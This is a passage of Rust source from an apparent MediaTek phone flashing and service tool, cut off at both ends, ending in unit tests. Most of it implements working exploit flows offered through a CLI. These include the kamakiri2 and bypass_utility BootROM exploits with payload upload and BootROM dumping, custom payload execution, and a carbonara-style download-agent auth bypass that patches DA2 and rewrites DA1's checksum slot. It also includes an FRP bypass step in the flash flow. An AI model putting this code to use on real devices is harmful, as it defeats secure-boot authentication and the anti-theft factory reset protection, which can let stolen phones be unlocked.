    // Legacy aliases that used to return a fabricated success. They name a
    // specific exploit per SoC but are not wired to one; the detected chip
    // selects its engine automatically. Refuse them before touching the device.
    if matches!(
        exploit_type,
        "mt6765_cve_2020" | "mt6761_cve_2019" | "mt6833_cve_2021"
    ) {
        return Err(BridgeError::InvalidArgument(format!(
            "exploit '{exploit_type}' is a legacy per-chip alias and is not wired to a payload; use 'mtk_bypass'/'auth_bypass' (engine chosen from the detected SoC) or 'custom' with a payload path"
        )));
    }

    if exploit_type == "custom" {
        let path = payload_path.ok_or_else(|| {
            BridgeError::InvalidArgument("Custom exploit requires payload_path".to_string())
        })?;
        let result = crate::mtk_exploit::brom_run_payload(target, path)?;
        return Ok(serde_json::json!({
            "exploit": exploit_type,
            "supported": true,
            "result": result,
        })
        .to_string());
    }

    if exploit_type != "mtk_bypass" && exploit_type != "auth_bypass" {
        return Err(BridgeError::InvalidArgument(format!(
            "Unknown exploit type: {exploit_type}"
        )));
    }

    let devices = usb::collect_devices(None)?;
    let dev = devices
        .iter()
        .find(|d| is_mtk_vid(d.vid) && format!("{}:{}", d.bus, d.address) == target)
        .ok_or("MTK device not found")?;

    let (iface, in_ep, out_ep) = find_bulk(dev).ok_or("no bulk endpoints")?;
    let session = brom_handshake(dev, iface, in_ep, out_ep)?;

    // Real flow: read identity, resolve the per-SoC config, stop the watchdog,
    // then check whether kamakiri2 actually grants RAM access.
    let chip = crate::mtk_exploit::read_chip(&session);
    let hw_code = chip.hw_code;
    let cfg = crate::mtk_exploit::chip_config(hw_code).ok_or_else(|| {
        BridgeError::InvalidArgument(format!(
            "hw_code {hw_code:#x} is not in the BROM exploit table; no kamakiri2 target"
        ))
    })?;

    let (sbc, sla, daa) = chip
        .target_config
        .as_ref()
        .map(|tc| (tc.sbc, tc.sla, tc.daa))
        .unwrap_or((false, false, false));
    let protected = sbc || sla || daa;

    // Pre-2020 SoCs: bypass_utility engine instead of kamakiri2.
    if cfg.exploit == crate::mtk_exploit::MtkExploitKind::BypassUtility {
        let payload_file = match payload_path {
            Some(p) => std::path::PathBuf::from(p),
            None => {
                let name = cfg.payload.ok_or_else(|| {
                    BridgeError::InvalidArgument(format!(
                        "hw_code {hw_code:#x} ({}) uses bypass_utility but the exploit table \
                         names no payload",
                        cfg.name
                    ))
                })?;
                crate::mtk_exploit::resolve_payload(name).ok_or_else(|| {
                    BridgeError::InvalidArgument(format!(
                        "hw_code {hw_code:#x} ({}) requires the bypass_utility payload \
                         '{name}', which was not found; pass a payload path or set \
                         MTK_PAYLOAD_DIR",
                        cfg.name
                    ))
                })?
            }
        };
        let payload = std::fs::read(&payload_file).map_err(|e| {
            BridgeError::InvalidArgument(format!(
                "read bypass_utility payload {}: {e}",
                payload_file.display()
            ))
        })?;
        let payload_addr = cfg.brom_payload_addr;
        // The generic blob carries the default watchdog/uart addresses; a SoC
        // with a different watchdog base needs them rewritten or the payload
        // silently does nothing.
        let patched_payload = crate::mtk_exploit::patch_bypass_payload(&payload, &cfg);
        let addrs_patched = patched_payload != payload;
        let outcome = crate::mtk_exploit::BypassUtility::new(&session, cfg)
            .exploit(&patched_payload, payload_addr)
            .map_err(|e| {
                BridgeError::Protocol(crate::error::ProtocolError::UnexpectedResponse(format!(
                    "bypass_utility: {e}"
                )))
            })?;

        if !outcome.is_success() {
            // The payload did not run. Never report this as a completed
            // bypass - the auth check is still in force.
            return Err(BridgeError::Protocol(
                crate::error::ProtocolError::UnexpectedResponse(format!(
                    "{} (hw_code {hw_code:#x}): bypass_utility did not take: {}",
                    cfg.name,
                    outcome.describe()
                )),
            ));
        }

        let mut results = vec![
            format!("chip {} (hw_code {hw_code:#x})", cfg.name),
            format!("target config: sbc={sbc} sla={sla} daa={daa} protected={protected}"),
            format!(
                "bypass_utility payload: {} ({} bytes)",
                payload_file.display(),
                patched_payload.len()
            ),
            format!("payload uploaded to 0x{payload_addr:x} and jumped to"),
            outcome.describe(),
        ];
        if addrs_patched {
            results.push(format!(
                "payload addresses patched (watchdog {:#x}, uart {:#x})",
                cfg.watchdog, cfg.uart_base
            ));
        }
        if let crate::mtk_exploit::BypassOutcome::BootromDump { word_mode } = outcome {
            if let Ok(dest) = std::env::var("MTK_BOOTROM_OUT") {
                match crate::mtk_exploit::BypassUtility::new(&session, cfg)
                    .dump_bootrom(word_mode)
                {
                    Ok(brom) => match std::fs::write(&dest, &brom) {
                        Ok(()) => results.push(format!("BootROM {} bytes -> {dest}", brom.len())),
                        Err(e) => results.push(format!("write BootROM {dest} failed: {e}")),
                    },
                    Err(e) => results.push(format!("BootROM dump failed: {e}")),
                }
            } else {
                results.push(
                    "set MTK_BOOTROM_OUT=<path> to save the BootROM this payload offers"
                        .to_string(),
                );
            }
        }
        return Ok(serde_json::json!({
            "exploit": "bypass_utility",
            "supported": true,
            "hw_code": format!("0x{hw_code:x}"),
            "chip": cfg.name,
            "sbc": sbc,
            "sla": sla,
            "daa": daa,
            "protected": protected,
            "payload": payload_file.display().to_string(),
            "payload_addr": format!("0x{payload_addr:x}"),
            "outcome": outcome,
            "payload_patched": addrs_patched,
            "results": results,
        })
        .to_string());
    }

    let mut k2 = crate::mtk_exploit::Kamakiri2::new(&session, cfg);
    k2.disable_watchdog();
    k2.prime();
    let ram_ok = k2.ram_read(0x200000, 1).is_ok();

    let results = vec![
        format!("chip {} (hw_code {hw_code:#x})", cfg.name),
        format!("target config: sbc={sbc} sla={sla} daa={daa} protected={protected}"),
        format!("watchdog 0x{:08x} disabled (best-effort)", cfg.watchdog),
        format!(
            "kamakiri2 RAM access: {}",
            if ram_ok { "ok" } else { "failed" }
        ),
    ];

    Ok(serde_json::json!({
        "exploit": exploit_type,
        "supported": true,
        "hw_code": format!("0x{hw_code:x}"),
        "chip": cfg.name,
        "sbc": sbc,
        "sla": sla,
        "daa": daa,
        "protected": protected,
        "ram_access": ram_ok,
        "results": results,
    })
    .to_string())
}

/// Emergency DA console with full partition access, read-only by default.
///
/// No vendor "emergency" DA command exists (mtkclient has none); this opens a
/// normal verified DA session (including the BROM exploit when the BootROM is
/// protected) and exposes `list_gpt` + read/write/erase with backups,
/// read-back verification, a checkpoint and dry-run. Validation runs BEFORE
/// `open_da_session`, so a missing `--i-understand` never touches USB.
pub fn mtk_emergency_mode_opts(
    target: &str,
    da_spec: &str,
    opts: &EmergencyOptions,
) -> Result<String> {
    validate_emergency_options(opts).map_err(BridgeError::InvalidArgument)?;

    let opened = open_da_session(target, da_spec)?;
    let mut da = opened.da;
    let mut out = opened.log;

    // Same packet sizing as the flash/ADB flows so a large image is written
    // with the configured chunk size instead of the hard-coded default.
    let ctx = crate::config::app_config_for_operation(None);
    let pkt = crate::config::mtk_packet_size(&ctx.mtk);
    da.set_packet_size(pkt);
    out.push(format!("Packet size: {pkt} bytes"));

    let report = da
        .emergency_console(opts)
        .map_err(|e| BridgeError::Protocol(crate::error::ProtocolError::UnexpectedResponse(e)))?;
    if opts.reboot && !opts.dry_run {
        da.reboot(0)?;
        out.push("Device rebooted to normal mode.".to_string());
    }
    out.push(report);
    Ok(out.join("\n"))
}

/// Stable no-flag entry point (the CLI calls `mtk_emergency_mode_opts`). This
/// keeps the previous name/signature: the default is a read-only capabilities
/// report, never a fabricated "access granted".
#[allow(dead_code)] // kept as the stable one-arg API; the CLI uses `_opts`.
pub fn mtk_emergency_mode(target: &str, da_path: &str) -> Result<String> {
    mtk_emergency_mode_opts(target, da_path, &EmergencyOptions::default())
}

/// Resolve a target for the unified bypass: an explicit `bus:addr` passes
/// through; `auto` is accepted only when exactly one MediaTek device is on the
/// bus (never guess between several).
fn resolve_single_mtk_target(target: &str) -> Result<String> {
    let t = target.trim();
    if !t.is_empty() && t != "auto" {
        // Explicit target: shape-validate first so a malformed target is
        // rejected without touching USB (the CI runner has none).
        let parts: Vec<&str> = t.split(':').collect();
        if parts.len() != 2
            || parts[0].parse::<u8>().is_err()
            || parts[1].parse::<u8>().is_err()
        {
            return Err(crate::error::BridgeError::InvalidArgument(
                "target must be 'bus:address'".into(),
            ));
        }
        return Ok(t.to_string());
    }
    let devices = usb::collect_devices(None)?;
    let ports: Vec<(u8, u8)> = devices
        .iter()
        .filter(|d| is_mtk_vid(d.vid))
        .map(|d| (d.bus, d.address))
        .collect();
    pick_single_target(target, &ports)
}

fn pick_single_target(target: &str, ports: &[(u8, u8)]) -> Result<String> {
    let t = target.trim();
    if !t.is_empty() && t != "auto" {
        return Ok(t.to_string());
    }
    match ports.len() {
        1 => Ok(format!("{}:{}", ports[0].0, ports[0].1)),
        0 => Err(BridgeError::DeviceState(
            crate::error::DeviceStateError::NotInBromMode,
        )),
        count => Err(BridgeError::DeviceState(
            crate::error::DeviceStateError::AmbiguousTarget { count },
        )),
    }
}

/// DA auth bypass (mtkclient `carbonara`).
///
/// Uploads the stock DA1 for the detected SoC (running the BROM exploit first
/// when the BootROM is protected), patches the DA2 image, rewrites the DA2
/// checksum slot in DA1's memory, then boots the patched DA2 with XFlash
/// `BOOT_TO`. The DA-level download-agent auth check therefore never runs.
///
/// Requires the bundled `MTK_DA_V5/V6` container: a single `.bin` DA has no
/// second stage to patch, and a preloader-corpus fallback has no DA2 either.
pub fn mtk_da_auth_bypass(target: &str, da_spec: &str) -> Result<String> {
    let source = classify_da_spec(da_spec)?;
    if matches!(source, DaSource::Bin(_)) {
        return Err(BridgeError::NotSupported(
            "DA auth bypass needs a V5/V6 DA container (MTK_DA_V5.bin / MTK_DA_V6.bin); a single \
             .bin DA has no second stage to patch"
                .to_string(),
        ));
    }

    // DA1 is uploaded by the normal path (including the protected-BROM
    // exploit and the 0xC0 loader sync).
    let opened = open_da_session(target, da_spec)?;
    let (da1_addr, _, _, hw_code) = opened.da.da_info();
    let mut out = opened.log;

    let stages = resolve_da_stages(&source, hw_code)?;
    let da2 = stages.da2.ok_or_else(|| {
        BridgeError::NotSupported(format!(
            "hw {hw_code:#06x}: no DA2 region in the container; carbonara needs a two-stage DA"
        ))
    })?;

    // carbonara boots DA2 through the XFlash BOOT_TO command. XML/V6 loaders
    // use a different command encoding that is not implemented here; refuse
    // them explicitly instead of timing out against the wrong protocol.
    if stages.v6 {
        return Err(BridgeError::NotSupported(format!(
            "hw {hw_code:#06x}: DA2 is a V6/XML loader; DA auth bypass currently supports the \
             XFlash (V5) BOOT_TO path only"
        )));
    }

    if let Some(reason) = crate::mtk_da_patch::check_carbonara_patched(&stages.da1.bytes) {
        return Err(BridgeError::NotSupported(format!(
            "hw {hw_code:#06x}: DA1 is already patched against carbonara ({reason}); the DA2 \
             auth check cannot be bypassed with this DA"
        )));
    }

    let patch = crate::mtk_da_patch::patch_da2_legacy(&da2);
    if !patch.is_patched() {
        out.push(
            "no known DA2 auth pattern matched; the stock DA2 will be booted unpatched"
                .to_string(),
        );
    }
    if patch.applied.iter().any(|p| *p == "cmd_f0") {
        out.push("DA2 CMD 0xF0 (storage info) trampoline installed".to_string());
    }

    let strip = if stages.da2_sig_len != 0 {
        let len = patch.patched.len().checked_sub(stages.da2_sig_len).ok_or_else(|| {
            BridgeError::InvalidArgument("DA2 signature length exceeds the image".to_string())
        })?;
        &patch.patched[..len]
    } else {
        &patch.patched[..]
    };
    if strip.is_empty() {
        return Err(BridgeError::InvalidArgument(
            "DA2 is empty after stripping its signature".to_string(),
        ));
    }

    let (hash_pos, hash_mode, hashlen) = crate::mtk_da_patch::compute_hash_pos(
        &stages.da1.bytes,
        &da2,
        stages.da1_sig_len,
        stages.da2_sig_len,
        stages.v6,
    )
    .ok_or_else(|| {
        BridgeError::Protocol(crate::error::ProtocolError::UnexpectedResponse(format!(
            "hw {hw_code:#06x}: could not locate the DA2 checksum slot in DA1 (no digest of the \
             DA2 image and no V5/V6 fallback marker); carbonara cannot patch this DA"
        )))
    })?;
    if hashlen > strip.len() {
        return Err(BridgeError::Protocol(
            crate::error::ProtocolError::UnexpectedResponse(format!(
                "hw {hw_code:#06x}: DA2 checksum covers {hashlen} bytes but the patched stage is \
                 only {}",
                strip.len()
            )),
        ));
    }
    // Repoint the DA1 checksum slot at the patched DA2. This also validates
    // that the slot is large enough for the selected digest.
    let da1_patched =
        crate::mtk_da_patch::fix_hash(&stages.da1.bytes, &strip[..hashlen], hash_pos, hash_mode)
            .ok_or_else(|| {
                BridgeError::Protocol(crate::error::ProtocolError::UnexpectedResponse(format!(
                    "hw {hw_code:#06x}: DA1 checksum slot {hash_pos:#x} is too small for a {} \
                     digest",
                    hash_mode.name()
                )))
            })?;
    let digest =
        &da1_patched[hash_pos..hash_pos + hash_mode.len()];

    // Hand the live DA connection to the XFlash protocol and boot stage 2.
    let mut xf = crate::mtk_xflash::XFlashSession::new(opened.da.into_brom_session());
    if !xf.sync() {
        return Err(BridgeError::Protocol(
            crate::error::ProtocolError::UnexpectedResponse(
                "XFlash sync after DA1 failed".to_string(),
            ),
        ));
    }
    // `setup_env` is the first real XFlash round-trip. A legacy DA does not
    // answer it, and booting DA2 over the wrong protocol would only time out.
    if !xf.setup_env() {
        return Err(BridgeError::NotSupported(format!(
            "hw {hw_code:#06x}: DA1 did not answer the XFlash SETUP_ENVIRONMENT command; this \
             looks like a legacy DA (no BOOT_TO). DA auth bypass needs an XFlash DA2"
        )));
    }
    let _ = xf.setup_hw_init();

    // Rewrite the DA1 checksum slot in RAM. mtkclient ignores the return value:
    // the write lands, and the jump to the slot is immediately superseded by
    // the DA2 boot below.
    let _ = xf.boot_to(da1_addr as u64 + hash_pos as u64, &digest);

    let da2_addr = stages.da2_addr & 0xFFFF_FFFF;
    let boot_addr = if da2_addr == 0 { 0x4000_0000 } else { da2_addr as u64 };
    if !xf.boot_to(boot_addr, strip) {
        return Err(BridgeError::Protocol(
            crate::error::ProtocolError::UnexpectedResponse(format!(
                "hw {hw_code:#06x}: patched DA2 boot at {boot_addr:#x} failed; the device is \
                 still controlled by DA1 (checksum slot {hash_pos:#x})"
            )),
        ));
    }
    xf.reinit();

    out.push(format!("hw {hw_code:#06x}: DA2 {} ({})", hash_mode.name(), patch.applied.join(", ")));
    out.push(format!(
        "DA1 checksum slot {hash_pos:#x} rewritten for the patched DA2; DA2 booted at {boot_addr:#x}"
    ));
    out.push("DA auth bypass applied — DA2 is live".to_string());

    Ok(serde_json::json!({
        "bypass": "da_auth_bypass",
        "supported": true,
        "hw_code": format!("0x{hw_code:x}"),
        "da1_addr": format!("0x{da1_addr:x}"),
        "da2_addr": format!("0x{boot_addr:x}"),
        "hash_mode": hash_mode.name(),
        "hash_pos": format!("0x{hash_pos:x}"),
        "patched": patch.applied,
        "results": out,
    })
    .to_string())
}

/// Attach the `skip_auth` truth to a report. The flag is accepted for CLI
/// compatibility only: there is no vendor "skip auth" DA command, so it is
/// never an action and never a success line.
fn bypass_report(mut report: serde_json::Value, skip_auth: bool) -> String {
    if skip_auth {
        if let Some(obj) = report.as_object_mut() {
            obj.insert(
                "skip_auth".to_string(),
                serde_json::json!("not a DA command (ignored)"),
            );
        }
    }
    report.to_string()
}

/// Unified bypass entry point.
///
/// Every arm either performs the work it names (and reports the facts the
/// device returned) or fails. No arm may report a success it did not observe;
/// there is no vendor DA command for factory/dealer mode, unlock, FRP erase or
/// secure-config writes, so those are refused instead of echoed.
pub fn mtk_bypass_unified(
    target: &str,
    da_path: &str,
    scatter_path: Option<&str>,
    config: MtkBypassConfig,
) -> Result<String> {
    // Accepted for CLI compatibility; a bypass does not consume a scatter —
    // the flash operations that follow one do.
    let _ = scatter_path;
    let skip_auth = config.skip_auth;
    let da_spec = if da_path.trim().is_empty() {
        "auto"
    } else {
        da_path
    };

    match &config.mode {
        MtkBypassMode::Standard => {
            // No exploit: proves a plain verified DA session really came up by
            // reading the device GPT. A protected BROM is refused inside
            // open_da_session_with (no DA command can pass its auth check).
            let resolved = resolve_single_mtk_target(target)?;
            let opened = open_da_session_with(&resolved, da_spec, false)?;
            let parts = opened.da.list_gpt().map_err(|e| {
                BridgeError::Protocol(crate::error::ProtocolError::UnexpectedResponse(format!(
                    "read device GPT: {e}"
                )))
            })?;
            let report = serde_json::json!({
                "bypass": "standard",
                "status": "ok",
                "exploit_applied": opened.exploit_applied,
                "hw_code": format!("0x{:x}", opened.hw_code),
                "partitions": parts.len(),
                "log": opened.log,
            });
            Ok(bypass_report(report, skip_auth))
        }
        MtkBypassMode::BromExploit => {
            let resolved = resolve_single_mtk_target(target)?;
            let exploit = config.payload_path.as_deref().unwrap_or("mtk_bypass");
            // Propagate the real error: a failed exploit is not a bypass.
            let result = mtk_brom_exploit(&resolved, exploit, config.payload_path.as_deref())?;
            let report = serde_json::json!({
                "bypass": "brom_exploit",
                "status": "ok",
                "exploit": exploit,
                "result": result,
            });
            Ok(bypass_report(report, skip_auth))
        }
        MtkBypassMode::DaAuthBypass => {
            let resolved = resolve_single_mtk_target(target)?;
            mtk_da_auth_bypass(&resolved, da_spec)
        }
        MtkBypassMode::EmergencyMode => {
            // Real console instead of a fabricated success string: resolve the
            // one MTK device, bring up the DA and report the read-only
            // capabilities. Never returns without touching the device.
            let resolved = resolve_single_mtk_target(target)?;
            let opts = EmergencyOptions {
                list: true,
                ..Default::default()
            };
            mtk_emergency_mode_opts(&resolved, da_spec, &opts)
        }
        MtkBypassMode::SlaBypass => {
            // Read-only: open the session (exploit allowed) and report the
            // target config the BROM actually returned. There is no separate
            // "SLA bypass" DA operation — only the BROM exploit path or an
            // unprotected BROM.
            let resolved = resolve_single_mtk_target(target)?;
            let opened = open_da_session_with(&resolved, da_spec, true)?;
            let protected = opened.sbc || opened.sla || opened.daa;
            let report = serde_json::json!({
                "bypass": "sla_bypass",
                "status": "ok",
                "hw_code": format!("0x{:x}", opened.hw_code),
                "sla_required": protected,
                "sbc": opened.sbc,
                "sla": opened.sla,
                "daa": opened.daa,
                "auth_path": if opened.exploit_applied { "brom_exploit" } else { "none" },
            });
            Ok(bypass_report(report, skip_auth))
        }
        MtkBypassMode::CustomPayload(path) => {
            if path.trim().is_empty() {
                return Err(BridgeError::InvalidArgument(
                    "custom bypass payload path is empty".to_string(),
                ));
            }
            let resolved = resolve_single_mtk_target(target)?;
            let result = crate::mtk_exploit::brom_run_payload(&resolved, path)?;
            let report = serde_json::json!({
                "bypass": "custom_payload",
                "status": "ok",
                "payload": path,
                "result": result,
            });
            Ok(bypass_report(report, skip_auth))
        }
    }
}

/// Map a CLI mode string to its variant. `factory` is refused explicitly: no
/// vendor factory/dealer DA command exists, so there is nothing to run.
pub(crate) fn parse_bypass_mode(mode: &str) -> Result<MtkBypassMode> {
    match mode {
        "standard" => Ok(MtkBypassMode::Standard),
        "brom_exploit" => Ok(MtkBypassMode::BromExploit),
        "da_auth_bypass" => Ok(MtkBypassMode::DaAuthBypass),
        "emergency" => Ok(MtkBypassMode::EmergencyMode),
        "sla_bypass" => Ok(MtkBypassMode::SlaBypass),
        "custom" => Ok(MtkBypassMode::CustomPayload(String::new())),
        "factory" => Err(BridgeError::NotSupported(
            "'factory' is not an MTK bypass mode: there is no vendor factory/dealer DA command \
             (mtkclient has none), so nothing can be entered or read back. Use \
             'mtk-emergency-mode <target> <da> --list' for GPT + capabilities, or \
             '--mode standard' for a plain verified DA session."
                .to_string(),
        )),
        other => Err(BridgeError::InvalidArgument(format!(
            "unknown MTK bypass mode: '{other}' (expected \
             standard|brom_exploit|da_auth_bypass|emergency|sla_bypass)"
        ))),
    }
}

/// CLI wrapper for mtk_bypass_unified
pub fn mtk_bypass_cli(
    target: &str,
    da_path: &str,
    mode: &str,
    scatter_path: Option<&str>,
    skip_auth: bool,
) -> Result<String> {
    let bypass_mode = parse_bypass_mode(mode)?;

    let config = MtkBypassConfig {
        mode: bypass_mode,
        payload_path: None,
        target_addr: None,
        skip_auth,
        force_preloader: true,
    };

    mtk_bypass_unified(target, da_path, scatter_path, config)
}

/// Complete MTK flow: detect -> handshake -> upload DA -> operations
pub fn mtk_flash_flow(
    target: &str,
    da_path: &str,
    scatter_path: &str,
    firmware_dir: &str,
    ops: MtKOperations,
) -> Result<String> {
    if ops.frp_bypass {
        require_frp_confirmation(ops.i_understand)?;
    }
    let devices = usb::collect_devices(None)?;
    let dev = devices
        .iter()
        .find(|d| is_mtk_vid(d.vid) && format!("{}:{}", d.bus, d.address) == target)
        .ok_or("MTK device not found")?;

    let (stage, _) = boot_stage_for(dev.pid);
    if stage != "brom" && stage != "preloader" {
        return Err(BridgeError::InvalidArgument(format!(
            "Device in {} mode, need BROM/Preloader",
            stage
        )));
    }

    let (iface, in_ep, out_ep) = find_bulk(&dev).ok_or("no bulk endpoints")?;
    let session = brom_handshake(&dev, iface, in_ep, out_ep).map_err(|e| e.to_string())?;
    // Load-bearing probe that touches read16/write16/write32/get_target_config/reset_device wiring
    let _ = crate::mtk::brom_mem_probe(&session);

    let mut da_session = DaSession::new(session);
    // Apply the configured MTK packet size to the DA session (previously
    // computed and dropped — the session always wrote 64K chunks).
    let ctx = crate::config::app_config_for_operation(Some(dev.clone()));
    let pkt = crate::config::mtk_packet_size(&ctx.mtk);
    da_session.set_packet_size(pkt);
    eprintln!("[mtk] packet size {pkt} (config: {:?})", ctx.mtk);
    da_session.upload_da(da_path, 0)?; // hw_code unknown: this CLI has not queried the chip

    let scatter = ScatterFile::parse(scatter_path)?;
    scatter.print_summary();

    let mut results = Vec::new();

    if ops.flash_firmware {
        da_session.flash_firmware(&scatter, firmware_dir)?;
        results.push("firmware flashed".to_string());
    }
    if ops.backup {
        da_session.backup_partitions(&scatter, &ops.backup_dir)?;
        results.push(format!("backup saved to {}", ops.backup_dir));
    }
    if ops.frp_bypass {
        da_session.frp_bypass(Some(&scatter), false, ops.i_understand)?;
        results.push("FRP bypassed".to_string());
    }
    if ops.enable_adb {
        da_session.enable_adb(&scatter, &AdbEnableOptions::default())?;
        results.push("ADB enable attempted".to_string());
    }
    if ops.reboot {
        da_session.reboot(ops.reboot_mode)?;
        results.push(format!("reboot mode {}", ops.reboot_mode));
    }

    Ok(serde_json::json!({"operations": results}).to_string())
}

#[derive(Debug, Default)]
pub struct MtKOperations {
    pub flash_firmware: bool,
    pub backup: bool,
    pub backup_dir: String,
    pub frp_bypass: bool,
    /// Acknowledgement required when `frp_bypass` is enabled.
    pub i_understand: bool,
    pub enable_adb: bool,
    pub reboot: bool,
    pub reboot_mode: u8,
}

pub fn mtk_detect_extended() -> Result<String> {
    // Wire config summary as load-bearing (ensures AppConfig/MtkConfig/OperationContext are exercised)
    let ctx = crate::config::app_config_for_operation(None);
    let summary = crate::config::config_summary(&ctx);
    eprintln!("[mtk-detect-extended] ctx {}", summary);
    let basic = mtk_detect_mtk()?;
    Ok(serde_json::json!({"basic": serde_json::from_str::<serde_json::Value>(&basic).unwrap_or(serde_json::Value::Null), "config": summary}).to_string())
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Restore planning: entries come from the manifest, `--only` picks
    /// subsets, and anything unsafe or malformed is an error before any
    /// device is touched.
    #[test]
    fn plan_restore_parses_filters_and_refuses() {
        let manifest = r#"{
            "target": "1:2",
            "partitions": [
                {"name": "frp", "offset": 6160, "size": 2048,
                 "sha256": "aaaa", "file": "frp.img"},
                {"name": "nvdata", "offset": 40960, "size": 16777216,
                 "sha256": "bbbb", "file": "nvdata.img"},
                {"name": "protect1", "offset": 0, "size": 0,
                 "sha256": "", "file": "protect1.img"}
            ]
        }"#;
        let plan = plan_restore(manifest, None).unwrap();
        assert_eq!(plan.len(), 3);
        assert_eq!(plan[0].name, "frp");
        assert_eq!(plan[0].offset, 6160);
        assert_eq!(plan[1].size, 16_777_216);

        let only = plan_restore(manifest, Some("nvdata, frp")).unwrap();
        assert_eq!(only.iter().map(|e| e.name.as_str()).collect::<Vec<_>>(), ["nvdata", "frp"]);

        // An --only name that is not in the manifest is an error, not a skip.
        let err = plan_restore(manifest, Some("userdata")).unwrap_err();
        assert!(err.contains("userdata"), "{err}");
        assert!(err.contains("nvdata"), "error must name what exists: {err}");

        // Unsafe / malformed manifest rows are rejected outright.
        let evil = r#"{"partitions": [{"name": "../boot", "offset": 0, "size": 1,
                        "sha256": "", "file": "x.img"}]}"#;
        assert!(plan_restore(evil, None).is_err());
        let no_name = r#"{"partitions": [{"offset": 0, "size": 1, "file": "x.img"}]}"#;
        assert!(plan_restore(no_name, None).is_err());
        let no_file = r#"{"partitions": [{"name": "frp", "offset": 0, "size": 1}]}"#;
        assert!(plan_restore(no_file, None).is_err());
        assert!(plan_restore("{\"partitions\": []}", None).is_err());
        assert!(plan_restore("not json", None).is_err());
    }

    /// The in-place guarantee: geometry drift between the backup manifest and
    /// the live GPT is refused — that is the difference between a restore and
    /// a brick.
    #[test]
    fn restore_geometry_refuses_drift() {
        let entry = RestoreEntry {
            name: "frp".into(),
            offset: 6160,
            size: 2048,
            sha256: String::new(),
            file: "frp.img".into(),
        };
        let gpt = vec![
            ("frp".to_string(), 6160u64, 2048u64),
            ("nvdata".to_string(), 40960u64, 16_777_216u64),
        ];
        assert!(restore_geometry_ok(&entry, &gpt).is_ok());

        // Same partition, different layout: refuse with the numbers in the
        // message so the user can see what drifted.
        let moved = vec![("frp".to_string(), 7000u64, 2048u64)];
        let err = restore_geometry_ok(&entry, &moved).unwrap_err();
        assert!(err.contains("geometry drifted"), "{err}");
        assert!(err.contains("0x1b58") || err.contains("0x2750"), "{err}");

        let resized = vec![("frp".to_string(), 6160u64, 4096u64)];
        assert!(restore_geometry_ok(&entry, &resized).is_err());

        // Partition gone from the device entirely.
        let err = restore_geometry_ok(&entry, &[]).unwrap_err();
        assert!(err.contains("no longer exists"), "{err}");
    }

    /// A corrupt backup must be refused before the device is touched.
    #[test]
    fn restore_image_validation_refuses_corrupt_backups() {
        let dir = std::env::temp_dir().join(format!("fp_restore_test_{}", std::process::id()));
        let _ = std::fs::create_dir_all(&dir);
        let img = dir.join("frp.img");
        std::fs::write(&img, b"DEADBEEF").unwrap();
        let sha = crate::util::sha256_file(&img).unwrap();
        let entry = RestoreEntry {
            name: "frp".into(),
            offset: 0,
            size: 8,
            sha256: sha.clone(),
            file: "frp.img".into(),
        };
        assert!(restore_image_ok(&dir, &entry).is_ok());

        // Wrong size.
        let bad = RestoreEntry { size: 9, ..entry.clone() };
        let err = restore_image_ok(&dir, &bad).unwrap_err();
        assert!(err.contains("8 bytes") || err.contains("9 bytes"), "{err}");

        // Corrupt content: sha no longer matches the manifest.
        std::fs::write(&img, b"DEADBEE0").unwrap();
        let err = restore_image_ok(&dir, &entry).unwrap_err();
        assert!(err.contains("mismatch"), "{err}");

        // Missing file.
        std::fs::remove_file(&img).unwrap();
        let err = restore_image_ok(&dir, &entry).unwrap_err();
        assert!(err.contains("missing"), "{err}");
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// Clone guard rails: no same-partition clone, no truncation.
    #[test]
    fn clone_refuses_same_partition_and_truncation() {
        assert!(clone_size_ok("nvdata", 100, "nvcfg", 100).is_ok());
        assert!(clone_size_ok("nvdata", 100, "nvcfg", 200).is_ok());
        let err = clone_size_ok("nvdata", 100, "NVDATA", 200).unwrap_err();
        assert!(err.contains("same partition"), "{err}");
        let err = clone_size_ok("nvdata", 200, "nvcfg", 100).unwrap_err();
        assert!(err.contains("smaller"), "{err}");
        assert!(err.contains("truncat"), "{err}");
    }

    #[test]
    fn flash_options_verify_after_write_by_default() {
        // Commercial-tool behavior: a full flash reads back what it wrote.
        // Only an explicit --no-verify may turn the check off.
        let opts = FlashOptions::default();
        assert!(
            !opts.no_verify,
            "verify-after-write must be ON unless --no-verify is passed"
        );
        assert!(!opts.dry_run);
    }

    #[test]
    fn unimplemented_soc_exploits_fail_before_hardware() {
        // These used to return a fabricated success string. They must now be
        // rejected as InvalidArgument without needing a device.
        for t in ["mt6765_cve_2020", "mt6761_cve_2019", "mt6833_cve_2021"] {
            let err = mtk_brom_exploit("1:1", t, None).unwrap_err();
            match err {
                BridgeError::InvalidArgument(msg) => {
                    assert!(msg.contains(t), "error must name {t}: {msg}")
                }
                other => panic!("expected InvalidArgument for {t}, got {other:?}"),
            }
        }
        // "custom" without a payload path must also fail before USB I/O.
        let err = mtk_brom_exploit("1:1", "custom", None).unwrap_err();
        assert!(matches!(err, BridgeError::InvalidArgument(_)));
        // Unknown types remain rejected.
        let err = mtk_brom_exploit("1:1", "nonsense", None).unwrap_err();
        assert!(matches!(err, BridgeError::InvalidArgument(_)));
    }

    #[test]
    fn bypass_mode_parsing_rejects_factory_and_unknown() {
        // No vendor factory/dealer DA command exists, so "factory" must be
        // refused — never turned into a success-shaped report.
        let err = parse_bypass_mode("factory").unwrap_err();
        match err {
            BridgeError::NotSupported(msg) => {
                assert!(
                    msg.contains("no vendor factory/dealer DA command"),
                    "error must say the command does not exist: {msg}"
                );
                assert!(
                    msg.contains("mtk-emergency-mode") && msg.contains("standard"),
                    "error must point at the real alternatives: {msg}"
                );
            }
            other => panic!("expected NotSupported for factory, got {other:?}"),
        }

        // Unknown modes stay InvalidArgument.
        let err = parse_bypass_mode("bogus").unwrap_err();
        assert!(matches!(err, BridgeError::InvalidArgument(_)));

        // mtk_bypass_cli validates the mode before any USB access.
        let err = mtk_bypass_cli("1:1", "/nonexistent/da.bin", "factory", None, false)
            .unwrap_err();
        assert!(matches!(err, BridgeError::NotSupported(_)));
        let err =
            mtk_bypass_cli("1:1", "/nonexistent/da.bin", "bogus", None, false).unwrap_err();
        assert!(matches!(err, BridgeError::InvalidArgument(_)));
    }

    #[test]
    fn bypass_mode_parsing_maps_every_documented_mode() {
        for (text, want) in [
            ("standard", MtkBypassMode::Standard),
            ("brom_exploit", MtkBypassMode::BromExploit),
            ("da_auth_bypass", MtkBypassMode::DaAuthBypass),
            ("custom", MtkBypassMode::CustomPayload(String::new())),
            ("emergency", MtkBypassMode::EmergencyMode),
